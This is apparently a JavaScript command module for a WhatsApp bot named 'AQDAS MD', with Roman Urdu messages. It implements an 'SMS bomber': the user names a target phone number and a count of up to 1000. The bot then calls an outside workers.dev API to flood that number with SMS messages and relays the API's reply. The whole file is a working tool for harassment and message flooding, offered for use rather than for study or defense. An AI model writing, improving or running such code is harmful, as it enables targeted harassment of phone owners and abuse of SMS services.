// ═══════════════════════════════════════════════════════════════════
//  AQDAS MD — SMS Bomber Command (.num) [Real Response Checker]
// ═══════════════════════════════════════════════════════════════════

import fs from 'fs';
import path from 'path';
import { fileURLToPath } from 'url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const states = new Map();
const hookedSocks = new WeakSet();
const sentMsgIds = new Set(); 

function ensureHook(ctx) {
    const sock = ctx.sock;
    if (!sock || hookedSocks.has(sock)) return;
    hookedSocks.add(sock);

    sock.ev.on('messages.upsert', async ({ messages, type }) => {
        if (type !== 'notify' && type !== 'append') return;

        for (const msg of messages) {
            try {
                if (!msg?.message || !msg.key?.remoteJid) continue;
                if (sentMsgIds.has(msg.key.id)) continue; 
                if (!msg.key.fromMe) continue; 
                
                const jid = msg.key.remoteJid;
                const state = states.get(jid);
                if (!state) continue;

                const text = msg.message.conversation || msg.message.extendedTextMessage?.text || '';
                if (!text) continue;

                if (/^[./!#]/.test(text.trim())) continue; 

                const reply = async (t) => {
                    const sent = await sock.sendMessage(jid, { text: t }).catch(() => {});
                    if (sent?.key?.id) sentMsgIds.add(sent.key.id);
                    return sent;
                };

                if (state.step === 'await_count') {
                    const cleanText = text.replace(/[^0-9]/g, ''); 
                    if (!cleanText) continue; 

                    const count = parseInt(cleanText);
                    if (count <= 0 || count > 1000) {
                        await reply('⚠️ *Galat Count!* Sirf 1 se 1000 ke darmiyan number likhein (Example: 50)');
                        continue;
                    }
                    
                    states.delete(jid); 

                    const stylishStart = `╭━━━〔 🚀 *BOOM REAL STARTED* 〕━━━╮\n` +
                                         `┃ 🎯 *Target* : ${state.phone}\n` +
                                         `┃ 🔢 *Count*  : ${count}\n` +
                                         `┃ ⚡ *Status* : Hitting API...\n` +
                                         `╰━━━━━━━━━━━━━━━━━━━━━━━━╯`;
                    await reply(stylishStart);

                    try {
                        const url = `https://api.ramzan-ahsan.workers.dev/api/sms?phone=${encodeURIComponent(state.phone)}&count=${count}`;
                        const res = await fetch(url);
                        
                        if (!res.ok) throw new Error(`HTTP Error: ${res.status}`);
                        
                        // ✅ Ab bot API ka asli jawab (JSON) read karega
                        const data = await res.json().catch(async () => {
                            const rawText = await res.text().catch(() => 'No response');
                            return { raw: rawText };
                        });

                        // Agar API mein success message hai toh dikhaye, warna poora JSON code dikhaye
                        let resultMsg = 'Bombing Complete (API Response Below)';
                        if (data.message) resultMsg = data.message;
                        else if (data.status) resultMsg = String(data.status);
                        else resultMsg = JSON.stringify(data).substring(0, 100); // Agar API kuch aur bheje

                        const stylishSuccess = `╭━━━〔 ✅ *API RESPONSE* 〕━━━╮\n` +
                                               `┃ 🎯 *Target* : ${state.phone}\n` +
                                               `┃ 🔢 *Count*  : ${count}\n` +
                                               `┃ 🟢 *API Ne Kaha* : \n${resultMsg}\n` +
                                               `╰━━━━━━━━━━━━━━━━━━━╯\n\n` +
                                               `⚠️ _Agar SMS nahi aya, toh iska matlab ye API fake hai ya dead hai._`;
                        await reply(stylishSuccess);

                    } catch (err) {
                        await reply(`❌ *API Error:* ${err.message}\n\n_Ye API down hai._`);
                    }
                }
            } catch (e) {
                console.error('[NumBomb Hook Error]:', e.message);
            }
        }
    });
}

export default {
    name: 'num',
    alias: ['numbomb', 'smsbomb', 'bomb'],
    category: 'tools',
    async run(ctx) {
        ensureHook(ctx);
        
        const text = ctx.text || '';
        const phone = text.trim().split(' ')[0]; 

        if (!phone || phone.length < 8) {
            return ctx.reply('📝 *Usage:* .num <phone_number>\n\nExample: .num 923001234567');
        }

        states.set(ctx.jid, { phone, step: 'await_count' });
        return ctx.reply(`🎯 *Target Set:* ${phone}\n\n🔢 *Max Count likhein* (Example: 50):`);
    }
};
